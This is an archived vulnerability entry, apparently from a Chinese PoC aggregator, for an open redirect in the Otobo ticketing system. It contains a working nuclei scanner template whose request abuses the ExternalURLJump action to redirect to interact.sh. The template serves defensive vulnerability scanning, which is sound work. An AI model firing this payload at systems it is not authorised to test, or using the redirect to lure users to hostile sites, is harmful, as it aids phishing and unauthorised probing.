---
title: 'otobo-open-redirect: Otobo - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: otobo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/otobo-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/iyzGgiXGX4dxiQh-k4FffPaGG-pcLyERfPMIInux9f67hpY5Y4SRas3gn6X6dQv8cwRiHZGG79y-
references:
- https://s4e.io/tools/otobo-open-redirect
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
---

# otobo-open-redirect: Otobo - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iyzGgiXGX4dxiQh-k4FffPaGG-pcLyERfPMIInux9f67hpY5Y4SRas3gn6X6dQv8cwRiHZGG79y-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：otobo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Otobo contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: otobo-open-redirect

info:
  name: Otobo - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: Otobo contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://huntr.dev/bounties/de64ac71-9d06-47cb-b643-891db02f2a1f/
    - https://github.com/rotheross/otobo
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,otobo,huntr,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/otobo/index.pl?Action=ExternalURLJump;URL=http://www.interact.sh'

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1
# digest: 4a0a0047304502205863a938897b6802b54795e51f99c78f9645c03e604804351825a3ae667910e3022100dd4f57ca751e93664c0e16d81b7627955136eb7b71ead40a2390457825adc496:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_otobo-open-redirect-otobo-open-redirect.yaml`](../../pocs/2025/2025_otobo-open-redirect-otobo-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/otobo-open-redirect.yaml
- https://s4e.io/tools/otobo-open-redirect
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
